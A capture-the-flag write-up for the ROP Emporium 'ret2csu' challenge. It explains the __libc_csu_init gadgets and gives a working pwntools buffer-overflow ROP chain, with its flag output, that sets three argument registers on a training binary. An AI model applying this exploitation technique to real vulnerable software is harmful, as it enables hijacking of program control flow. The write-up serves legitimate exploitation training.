# ret2csu - ROP Emporium Challenge Writeup

## Challenge Overview

**Challenge Name:** ret2csu  
**Source:** [ROP Emporium](https://ropemporium.com/challenge/ret2csu.html)

**Objective:** Call `ret2win(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)`
from the shared library `libret2csu.so` to win the challenge.

**The Problem:** Unlike previous challenges, this binary has almost no useful
ROP gadgets. Specifically, there's no `pop rdx` gadget, making it impossible to
control the third argument register (RDX) using traditional ROP techniques.

## Background

### The x86-64 Calling Convention

In x86-64 Linux, function arguments are passed in registers:
- **1st argument:** RDI
- **2nd argument:** RSI  
- **3rd argument:** RDX
- **4th argument:** RCX
- **5th argument:** R8
- **6th argument:** R9

To call `ret2win(arg1, arg2, arg3)`, we need:
```
RDI = 0xdeadbeefdeadbeef
RSI = 0xcafebabecafebabe
RDX = 0xd00df00dd00df00d
```

### The Problem: Missing Gadgets

Let's check what gadgets are available:

```bash
$ ropper --file ret2csu --search "pop rdx"
[INFO] Load gadgets from cache
[INFO] Searching for gadgets: pop rdx

[INFO] File: ret2csu
(no results)
```

**No `pop rdx` gadget exists!** This is the core challenge.

## Binary Analysis

### Security Features

```bash
$ checksec --file=ret2csu
RELRO           STACK CANARY      NX            PIE             
Partial RELRO   No canary found   NX enabled    No PIE          
```

### Buffer Overflow

The binary has a standard buffer overflow in the `pwnme()` function. We can
overflow the buffer with 40 bytes of junk to reach the return address.

## The ret2csu Technique

### What is ret2csu?

The **ret2csu** (return-to-csu) technique exploits the `__libc_csu_init()`
function that exists in virtually every dynamically-linked ELF binary compiled
with GCC. This function is part of the C runtime initialization code and
contains useful gadgets for controlling multiple registers.

This technique was first documented in the paper 
["Return-to-csu: A New Method to Bypass 64-bit Linux ASLR"](https://i.blackhat.com/briefings/asia/2018/asia-18-Marco-return-to-csu-a-new-method-to-bypass-the-64-bit-Linux-ASLR-wp.pdf) 
presented at BlackHat Asia 2018.

### Analyzing __libc_csu_init

Let's disassemble this function:

```asm
0000000000400640 <__libc_csu_init>:
  400640:   push   r15
  400642:   push   r14
  400644:   mov    r15,rdx              ; Save rdx (3rd arg)
  400647:   push   r13
  400649:   push   r12
  40064b:   lea    r12,[rip+0x20079e]   ; r12 = 0x600df0 (__init_array_start)
  400652:   push   rbp
  400653:   lea    rbp,[rip+0x20079e]   ; rbp = 0x600df8 (__init_array_end)
  40065a:   push   rbx
  40065b:   mov    r13d,edi             ; Save edi (1st arg)
  40065e:   mov    r14,rsi              ; Save rsi (2nd arg)
  400661:   sub    rbp,r12
  400664:   sub    rsp,0x8
  400668:   sar    rbp,0x3              ; Divide by 8 (number of function pointers)
  40066c:   call   _init
  400671:   test   rbp,rbp
  400674:   je     400696               ; Skip loop if rbp == 0
  400676:   xor    ebx,ebx              ; rbx = 0 (loop counter)

  ; ===== GADGET 1: The "mov" gadget =====
  400680:   mov    rdx,r15              ; rdx = r15  ← Control RDX!
  400683:   mov    rsi,r14              ; rsi = r14  ← Control RSI!
  400686:   mov    edi,r13d             ; edi = r13d ← Control RDI!
  400689:   call   QWORD PTR [r12+rbx*8] ; Call function pointer
  40068d:   add    rbx,0x1
  400691:   cmp    rbp,rbx
  400694:   jne    400680               ; Loop if rbx != rbp

  ; ===== GADGET 2: The "pop" gadget =====
  400696:   add    rsp,0x8
  40069a:   pop    rbx
  40069b:   pop    rbp
  40069c:   pop    r12
  40069e:   pop    r13
  4006a0:   pop    r14
  4006a2:   pop    r15
  4006a4:   ret
```

### The Two Gadgets

**Gadget 1 (0x400680):** The "mov" gadget
- Moves values from r15, r14, r13d into rdx, rsi, edi
- Calls a function pointer at `[r12 + rbx*8]`
- This is our way to control all three argument registers!

**Gadget 2 (0x40069a):** The "pop" gadget  
- Pops 6 values into rbx, rbp, r12, r13, r14, r15
- Returns to next ROP gadget
- This is how we set up the registers for Gadget 1

### The Strategy

1. Use Gadget 2 to populate rbx, rbp, r12, r13, r14, r15
2. Jump to Gadget 1 which moves r13→rdi, r14→rsi, r15→rdx
3. Ensure the `call [r12 + rbx*8]` doesn't crash
4. Exit the loop cleanly and continue our ROP chain

## The Tricky Part: The Function Pointer Call

The instruction at `0x400689` is:
```assembly
call QWORD PTR [r12+rbx*8]
```

This dereferences `r12 + rbx*8` and calls whatever function pointer is stored there. We need to:

1. **Make it point to valid code** (so we don't crash)
2. **Make the function return** (so execution continues)
3. **Exit the loop** (so we don't call it again)

### Understanding the .init_array

The `.init_array` section contains function pointers called during program initialization:

```bash
$ readelf -x .init_array ret2csu
Hex dump of section '.init_array':
  0x00600df0 00064000 00000000                   ..@.....

$ readelf -x .fini_array ret2csu  
Hex dump of section '.fini_array':
  0x00600df8 d0054000 00000000                   ..@.....
```

Memory layout:
```
0x600df0: 0x0000000000400600  → frame_dummy()
0x600df8: 0x00000000004005d0  → __do_global_dtors_aux()
```

Both are safe C runtime functions that will simply return.

### Controlling the Loop

To avoid infinite loops and multiple calls:

```asm
40068d:   add    rbx,0x1          ; rbx += 1
400691:   cmp    rbp,rbx          ; Compare rbp with rbx
400694:   jne    400680           ; Loop if not equal
```

**Solution:** Set `rbx = 0` and `rbp = 1` (or `rbx = 1` and `rbp = 2`)

With `rbx = 1`, `rbp = 2`:
- Calls `[0x600df0 + 1*8] = [0x600df8]` → `__do_global_dtors_aux()`
- After the call, `rbx` becomes 2
- `cmp rbp, rbx` → `cmp 2, 2` → equal, so **no jump**
- Continues to the pop gadget and exits cleanly!

## The Exploit

### ROP Chain Breakdown

```python
import pwn
import sys

# Gadget addresses
pop_rbx_rbp_r12_r13_r14_r15 = pwn.p64(0x000000000040069a)  # Pop gadget
mov_csu = pwn.p64(0x00400680)                               # Mov gadget
pop_rdi = pwn.p64(0x00000000004006a3)                       # pop rdi; ret
ret2win = pwn.p64(0x00400510)                               # PLT entry

sys.stdout.buffer.write(
    b"A" * 40                           # Overflow buffer
    
    # === STEP 1: Use pop gadget to set up registers ===
    + pop_rbx_rbp_r12_r13_r14_r15
    + pwn.p64(0x1)                      # rbx = 1 (loop counter)
    + pwn.p64(0x2)                      # rbp = 2 (loop limit)
    + pwn.p64(0x600df0)                 # r12 = init_array_start
    + pwn.p64(0xdeadbeefdeadbeef)       # r13 = arg1 (rdi)
    + pwn.p64(0xcafebabecafebabe)       # r14 = arg2 (rsi)
    + pwn.p64(0xd00df00dd00df00d)       # r15 = arg3 (rdx)
    
    # === STEP 2: Jump to mov gadget ===
    + mov_csu                           # 0x400680
    # This will:
    # - mov rdx, r15  (set rdx = 0xd00df00dd00df00d)
    # - mov rsi, r14  (set rsi = 0xcafebabecafebabe)
    # - mov edi, r13d (set rdi = 0xdeadbeefdeadbeef)
    # - call [0x600df8] (__do_global_dtors_aux)
    # - add rbx, 1    (rbx = 2)
    # - cmp rbp, rbx  (2 == 2, so no jump)
    # - continues to pop gadget...
    
    # === STEP 3: Clean up the stack ===
    + pwn.p64(0x0) * 7                  # Dummy values for add rsp,8 + 6 pops
    
    # === STEP 4: Set rdi again (it got clobbered) ===
    + pop_rdi
    + pwn.p64(0xdeadbeefdeadbeef)       # rdi = arg1
    
    # === STEP 5: Call ret2win ===
    + ret2win                           # Jump to ret2win@plt
)
```

## Running the Exploit

```bash
$ python3 exploit.py | ./ret2csu
ret2csu by ROP Emporium
x86_64

Check out https://ropemporium.com/challenge/ret2csu.html for information on this challenge.

> Thank you!
ROPE{a_placeholder_32byte_flag!}
```

The flag is revealed.

## Additional Resources

- [BlackHat Asia 2018 Paper - Return-to-csu](https://i.blackhat.com/briefings/asia/2018/asia-18-Marco-return-to-csu-a-new-method-to-bypass-the-64-bit-Linux-ASLR-wp.pdf)
- [ROP Emporium Challenges](https://ropemporium.com/)
- [x86-64 Calling Convention](https://en.wikipedia.org/wiki/X86_calling_conventions#System_V_AMD64_ABI)
- [ELF Binary Format](https://en.wikipedia.org/wiki/Executable_and_Linkable_Format)

---
